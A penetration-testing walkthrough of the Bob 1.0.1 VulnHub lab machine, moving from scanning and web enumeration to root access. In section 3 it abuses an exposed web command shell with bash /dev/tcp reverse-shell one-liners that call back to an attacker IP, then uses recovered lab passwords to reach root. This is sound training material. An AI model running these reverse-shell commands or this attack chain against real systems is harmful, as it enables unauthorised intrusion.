---
title: "CTF: Bob 1.0.1"
date: 2026-12-16
draft: false
github_link: ""
author: "nosebleeeddd"
tags:
  - CTF
  - Writeup
  - Easy
  - Vulnhub
image: /images/rtAC51u.jpg
description: "A penetration testing walkthrough of the Bob 1.0.1 VulnHub machine, covering network discovery, web enumeration, initial access, credential extraction, and privilege escalation."
toc: 
---

# Bob 1.0.1 — VulnHub Writeup

## Overview

This writeup documents the enumeration and exploitation process used to compromise the **Bob 1.0.1** VulnHub virtual machine.

The objective was to identify exposed services, discover an initial entry point, obtain valid user credentials, escalate privileges, and retrieve the machine's flag.

**Target:** Bob 1.0.1  
**Difficulty:** Easy  
**Platform:** VulnHub  
**Attacker Machine:** Kali Linux

---

## 1. Reconnaissance

### Host Discovery

The first step was identifying active hosts on the local lab network.

```bash
sudo netdiscover -i eth0 -r 192.168.155.0/24
```

The target machine was identified at:

```text
192.168.155.148
```

### Port Scanning

An Nmap scan was performed to identify exposed ports and enumerate running services.

```bash
sudo nmap -sC -sV -p- 192.168.155.148
```

**Scan Results:**

| Port | Service | Version |
|---|---|---|
| 80/tcp | HTTP | Apache 2.4.25 (Debian) |
| 25468/tcp | SSH | OpenSSH 7.4p1 |

Additional HTTP enumeration revealed several entries in `robots.txt`:

```text
/login.php
/dev_shell.php
/lat_memo.html
/passwords.html
```

These entries provided potential attack surface for further web application investigation.

---

## 2. Web Application Enumeration

### Directory Discovery

With HTTP exposed on port 80, the web server was investigated for additional accessible resources.

Gobuster was used to enumerate directories and files:

```bash
gobuster dir \
-u http://192.168.155.148 \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
-x txt,bak,html,php
```

The `robots.txt` file revealed a particularly interesting endpoint:

```text
/dev_shell.php
```

Further investigation of this page revealed a command execution interface that allowed commands to be executed on the target system.

This provided an opportunity to establish an initial foothold.

---

## 3. Initial Access — Reverse Shell

The exposed development shell was used to attempt to establish a reverse shell back to the attacking machine.

An initial attempt was made using:

```bash
bash -i >& /dev/tcp/10.0.0.1/8080 0>&1
```

This attempt was unsuccessful.

A second attempt wrapped the command in a Bash subshell:

```bash
bash -c 'bash -i >& /dev/tcp/10.0.0.1/8080 0>&1'
```

After an initial error, the second attempt successfully established a connection to the listening attacker machine.

**Note:** Replace `10.0.0.1` with your Kali machine's lab interface IP address.

### Shell Stabilization

Once access was established, the shell was upgraded to a more interactive Bash session using Python:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

This provided a more usable shell for further enumeration.

---

## 4. Post-Exploitation Enumeration

With initial access established, the filesystem was investigated for potentially useful files, credentials, and privilege escalation opportunities.

Navigation to Bob's home directory revealed an interesting directory:

```bash
cd /home/bob/
ls -la
```

### Hidden Credential Discovery

Inside the `Not_Porn` directory, several shell scripts were discovered.

Upon inspecting the files, a pattern became apparent: the first letter of each filename formed a password.

This password was used to decrypt an encrypted file located in Bob's directory:

```text
/bob/login.txt.gpg
```

The discovered passphrase was:

```text
HARPOCRATES
```

### Transferring the Encrypted File

A temporary Python HTTP server was started on the compromised machine to transfer the encrypted file to Kali.

On the target:

```bash
python3 -m http.server 8000
```

On Kali:

```bash
wget http://192.168.155.148:8000/login.txt.gpg
```

This allowed the encrypted file to be retrieved for offline decryption.

---

## 5. Credential Extraction

The encrypted file was decrypted using GPG:

```bash
gpg login.txt.gpg
```

**Passphrase:**

```text
HARPOCRATES
```

The decrypted contents revealed SSH credentials:

| Username | Password |
|---|---|
| bob | bob0cat |

These credentials provided a more stable access method than the initial reverse shell.

---

## 6. Privilege Escalation

### SSH Access

Using the recovered credentials, an SSH connection was established to the target on its non-standard SSH port.

```bash
ssh -p 25468 bob@192.168.155.148
```

After successfully authenticating as `bob`, local privilege escalation was attempted.

### Root Access

The `su` command was used to switch to the root account:

```bash
su
```

When prompted, the following password was supplied:

```text
b0bcat_
```

Authentication succeeded, granting root-level access to the machine.

---

## 7. Flag Retrieval

With root access established, the filesystem was navigated to locate the flag.

```bash
cd ..
cat flag.txt
```

The flag was successfully retrieved, completing the machine.

---

## 8. Attack Path Summary

The compromise followed this sequence:

1. **Reconnaissance:** Identified the target using Netdiscover.
2. **Enumeration:** Discovered HTTP and SSH services using Nmap.
3. **Web Enumeration:** Identified interesting endpoints through `robots.txt` and Gobuster.
4. **Initial Access:** Exploited the exposed development shell to obtain command execution.
5. **Post-Exploitation:** Investigated Bob's home directory and discovered password clues.
6. **Credential Extraction:** Recovered SSH credentials by decrypting `login.txt.gpg`.
7. **Privilege Escalation:** Authenticated as root using `su`.
8. **Objective:** Retrieved the root flag.

## 9. Lessons Learned

This machine demonstrates several important penetration-testing concepts:

- **Information Disclosure:** Files such as `robots.txt` can expose interesting application endpoints.
- **Web Application Security:** Exposed development functionality can introduce serious command execution vulnerabilities.
- **Filesystem Enumeration:** Unusual directories and scripts may contain clues to credentials or other sensitive information.
- **Credential Security:** Encrypted files do not provide meaningful protection when their passphrases can be recovered from the filesystem.
- **Privilege Escalation:** Reused or discoverable credentials can allow an attacker to transition from a low-privileged account to root.

**Conclusion:** Bob 1.0.1 demonstrates how seemingly minor information disclosures and insecure development functionality can contribute to a complete system compromise.
